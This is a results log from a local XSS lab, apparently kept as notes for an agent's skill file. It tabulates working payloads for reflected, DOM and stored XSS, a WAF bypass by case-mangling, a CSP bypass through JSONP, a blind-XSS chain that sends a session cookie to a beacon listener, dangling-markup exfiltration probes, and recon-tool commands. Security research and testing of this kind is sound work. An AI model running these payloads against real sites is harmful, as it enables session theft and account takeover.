# XSS lab — correlated results (payload → real browser/tool verdict)

Run 2026-09-21, local lab `http://127.0.0.1:8899` (authorized self-research). Execution proof = Playwright headless Chromium `dialog` event (message == `document.domain` == `127.0.0.1`) or a `beacon.log` hit. Screenshots in `evidence/`.

## Reflected / DOM / stored — execution confirmed
| Class / route | Payload (raw) | Verdict | Signal |
|---|---|---|---|
| Between-tags `/r/html` | `<svg onload=alert(document.domain)>` | ✅ executed | dialog:alert "127.0.0.1" |
| Attribute `/r/attr` | `"><svg onload=alert(document.domain)>` | ✅ executed | dialog:alert "127.0.0.1" |
| JS string `/r/js` | `'-alert(document.domain)-'` | ✅ executed | dialog:alert "127.0.0.1" |
| Template literal `/r/tmpl` | `${alert(document.domain)}` | ✅ executed | dialog:alert "127.0.0.1" |
| href/URI `/r/href` | `javascript:alert(document.domain)` | ✅ executed **on click** | dialog:alert (after `page.click`) |
| DOM hash→innerHTML `/dom` | `#<img src=x onerror=alert(document.domain)>` | ✅ executed | dialog:alert; needs URL-encoded fragment (page does `decodeURIComponent`) |
| Stored `/comments` | `<img src=x onerror=alert(document.domain)>` | ✅ executed for viewer | dialog:alert |

## Filter / CSP — the discriminating cases
| Case | Payload | Verdict | Note |
|---|---|---|---|
| Naive WAF `/r/filtered` (strips `script`/`onerror`/`onload`/`alert`, case-sensitive) | `<script>alert(1)</script>` | ❌ neutralized → `<>(1)</>` | blocklist works on the obvious form |
| …same WAF, bypass | `<svg OnLoad=confirm(document.domain)>` | ✅ executed | case-mangling (`OnLoad`) + non-listed sink (`confirm`) beats it |
| CSP `script-src 'self'` inline | `<svg onload=alert(document.domain)>` | ❌ blocked | console: *"Executing inline event handler violates … 'script-src 'self''"* — correct negative |
| CSP same-policy, JSONP bypass | `"><script src="/jsonp?callback=alert(document.domain)"></script>` | ✅ executed | same-origin `/jsonp` is allowed by `'self'` → smuggles code |

## Blind XSS — full chain, with data exfil
- Attacker `POST /ticket` body = `<img src=x onerror="new Image().src='/beacon?tag=ticket&c='+document.cookie">`.
- Privileged viewer loads `/admin/inbox` (simulated admin console, cookie `sessionid=SECRET123` present).
- **beacon.log:** `{"path":"/beacon?tag=ticket&c=sessionid=SECRET123","referer":"http://127.0.0.1:8899/admin/inbox","cookie":"sessionid=SECRET123"}`
- ✅ Proven: payload fires in a *different, privileged* context I never see, and exfiltrates the session cookie to the listener. This is the P2 (non-priv→admin) scenario.

## Dangling markup — mitigation empirically confirmed
- Swallowing payload `"><img src='/beacon?leak=` on `/r/dangle` (secret `SECRET-CSRF-9f83a1` later in page): **no beacon hit**.
- Control (non-swallowing) `"><img src=/beacon?ctrl=1>`: **beacon HIT `/beacon?ctrl=1`**.
- ∴ The network/img path works; the *swallowing* form is blocked → **modern Chromium blocks `<img>` URLs that absorbed raw `<`** (the documented dangling-markup mitigation). Don't rely on img-src token exfil against current Chrome; it may still work in other engines/sinks or where no `<`/newline is swallowed.

## Recon toolchain — installed + CURRENT syntax verified against the lab
| Tool | Version | Verified invocation | Result on lab |
|---|---|---|---|
| gau | 2.2.4 | `gau target` | URL harvest OK |
| gf | (tomnomnom) | `… | gf xss` (pattern present) | matched `?q=` param URL, dropped non-param |
| uro | pipx | `… | uro` | installed via **pipx** (Python, not Go) |
| Gxss | latest | `cat urls | Gxss` | flagged `q` reflects |
| kxss | latest | `cat urls | kxss` | **`Unfiltered: [" ' < > $ | ( ) \` : ; { }]` on `q`** — the key signal |
| arjun | latest | `arjun -u <URL>` | installed (hidden-param brute) |
| dalfox | **3.2.3** | **`dalfox url --url '<URL>'`** (v3 changed CLI; old `dalfox url <URL>` / `dalfox scan` are wrong) | `[POC][V][GET][inHTML] …q=<svg onload=alert(1) class=…>` — **verified** |

## Harness lessons (fold into skill)
- PoC signal that a machine can assert: Playwright `page.on('dialog')` message === `document.domain`. For beacon classes, a listener log line. This is the automatable "correlating result."
- URL-encode payloads when building URLs programmatically; a raw fragment/param broke two of my first runs (harness bug, not technique).
- Version-drift is real and silent: dalfox v3 syntax, uro being Python, `timeout`→`gtimeout` on macOS. Always `--help` before trusting a flag.
